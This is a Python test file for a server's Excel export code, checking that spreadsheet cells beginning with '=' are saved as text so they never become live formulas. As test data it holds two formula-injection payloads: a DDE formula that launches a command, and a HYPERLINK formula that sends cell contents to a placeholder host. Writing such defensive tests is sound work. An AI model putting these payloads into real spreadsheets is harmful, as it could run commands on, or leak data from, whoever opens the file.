"""No workbook this server builds hands Excel a formula to run.

Every one of the four is made of values that came out of a customer's own
spreadsheet, and all four are downloaded and sent back to that customer. A
cell holding `=cmd|' /C calc'!A0` used to arrive as text and leave as a live
formula, in a file carrying Mythics' name: openpyxl reads a leading `=` as
the author's intent and writes `<f>`, which Excel evaluates on open.

The value has to survive exactly as it was typed - the customer is being
asked to correct what is in that cell - so the cell is declared a string
rather than having an apostrophe put in front of it. The CSV exports take the
same care the only way a CSV can (`charlie.routers.audit`), and
`test_audit.py` covers those.
"""

import io
import zipfile

from openpyxl import load_workbook

from charlie.oracle.hdl import Message
from charlie.services import error_report, failures, transform, value_maps

# What a formula injection looks like in a spreadsheet somebody emailed in.
ATTACK = "=cmd|' /C calc'!A0"
# A second one, because the first is only dangerous where Excel evaluates it.
HYPERLINK = '=HYPERLINK("http://example.invalid?x="&A1,"click")'


def formulas(data: bytes) -> list[str]:
    """Every cell the .xlsx declares as a formula, by sheet."""
    found: list[str] = []
    with zipfile.ZipFile(io.BytesIO(data)) as book:
        for name in book.namelist():
            if name.startswith("xl/worksheets/sheet"):
                text = book.read(name).decode()
                found += [part.split("</f>")[0] for part in text.split("<f>")[1:]]
    return found


def values(data: bytes) -> list[str]:
    sheet = load_workbook(io.BytesIO(data), read_only=True).worksheets[0]
    return [str(cell) for row in sheet.values for cell in row if cell is not None]


def test_the_transformed_sheet_keeps_a_formula_as_text() -> None:
    result = transform.Result(
        headers=["PersonNumber", "LastName"], rows=[[ATTACK, HYPERLINK]], notes=[]
    )
    data = transform.to_xlsx("PersonName", result)
    assert formulas(data) == []
    assert ATTACK in values(data)
    assert HYPERLINK in values(data)


def test_the_transformation_template_keeps_one_as_text() -> None:
    data = value_maps.template("Worker", "PersonName", [ATTACK])
    assert formulas(data) == []
    assert ATTACK in values(data)


def test_the_error_report_keeps_one_as_text() -> None:
    report = error_report.build(
        [
            Message(
                dat_file="Worker.dat",
                line=2,
                business_object="Worker",
                process="Load",
                user_key=ATTACK,
                source_system_owner="MYTHICS",
                source_system_id="1",
                kind="ERROR",
                text=HYPERLINK,
                details="",
            )
        ],
        business_object="Worker",
        request_id="REQ-1",
    )
    assert formulas(report.data) == []
    assert ATTACK in values(report.data)


def test_the_failed_records_workbook_keeps_one_as_text() -> None:
    sheet = failures.Sheet(component="PersonName", headers=["PersonNumber", "Errors"])
    sheet.failures = [failures.Failure(line=2, row=[ATTACK, ""], errors=[HYPERLINK])]
    data = failures.book([sheet])
    assert formulas(data) == []
    assert ATTACK in values(data)
    assert HYPERLINK in values(data)
